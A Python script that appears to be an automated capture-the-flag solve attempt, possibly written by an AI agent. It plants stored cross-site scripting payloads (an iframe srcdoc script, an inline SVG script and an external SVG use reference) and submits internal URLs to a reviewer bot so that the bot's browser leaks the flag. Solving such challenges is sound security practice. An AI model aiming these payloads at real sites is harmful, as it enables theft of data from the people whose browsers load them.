#!/usr/bin/env python3
from __future__ import annotations

import html
import importlib.util
import json
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent


def load_remote_helpers():
    path = ROOT / "32_remote_reviewer_browser_diff_probe.py"
    spec = importlib.util.spec_from_file_location("codex32_remote_helpers", path)
    if spec is None or spec.loader is None:
        raise RuntimeError("failed to load remote helpers")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def main() -> int:
    mod = load_remote_helpers()
    marker = "codex40r" + str(int(time.time()))
    report: dict = {"marker": marker, "source": "remote reviewer variants after allocator recovered", "results": []}
    instance = None
    try:
        instance = mod.start_instance(report)
        urls = mod.extract_urls(instance)
        web = urls.get("web") or urls.get("Web")
        review = urls.get("review") or urls.get("Review")
        if not web or not review:
            raise RuntimeError("missing web/review urls: " + json.dumps(urls))
        report["urls"] = {"web": web, "review": review}

        source_slot = "codex40_remote_external_source"
        source_svg = '<svg xmlns="http://www.w3.org/2000/svg"><g id="x"><script>' + mod.js(source_slot, marker) + "</script></g></svg>"
        source_loc = mod.create_raw_view(web, source_svg, "external-source")
        report["external_source"] = source_loc

        cases = [
            ("srcdoc-script", "codex40_remote_srcdoc", '<iframe srcdoc="' + html.escape("<script>" + mod.js("codex40_remote_srcdoc", marker) + "</script>", quote=True) + '"></iframe>'),
            ("inline-svg-script", "codex40_remote_inline_svg", '<svg xmlns="http://www.w3.org/2000/svg"><script>' + mod.js("codex40_remote_inline_svg", marker) + "</script></svg>"),
            ("external-svg-use", source_slot, '<svg xmlns="http://www.w3.org/2000/svg"><use href="' + source_loc + '#x"></use></svg>'),
        ]
        for label, slot, markup in cases:
            loc = mod.create_raw_view(web, markup, label)
            internal = "http://127.0.0.1:8080" + loc
            before = mod.read_drop(web, slot)
            review_result = mod.submit_review(review, internal)
            time.sleep(16)
            after = mod.read_drop(web, slot)
            report["results"].append({"label": label, "slot": slot, "location": loc, "internal_url": internal, "before": before, "review": review_result, "after": after})
            if "NHNC{" in after:
                break
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
    finally:
        if instance is not None:
            report["delete_response"] = mod.delete_instance(instance)
        (ROOT / "40_remote_remaining_browser_variants.json").write_text(json.dumps(report, indent=2, sort_keys=True))
        lines = ["# remote remaining browser variants", f"marker={marker}"]
        if "urls" in report:
            lines.append("urls=" + json.dumps(report["urls"], sort_keys=True))
        if "exception" in report:
            lines.append("exception=" + json.dumps(report["exception"], sort_keys=True))
        for row in report.get("results", []):
            flagish = " FLAG?" if "NHNC{" in row.get("after", "") else ""
            lines.append(f"{row['label']}: review_status={row['review']['status']} after={row['after']!r}{flagish}")
        lines.append("delete=" + json.dumps(report.get("delete_response"), sort_keys=True))
        (ROOT / "40_remote_remaining_browser_variants.out").write_text("\n".join(lines) + "\n")
        print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
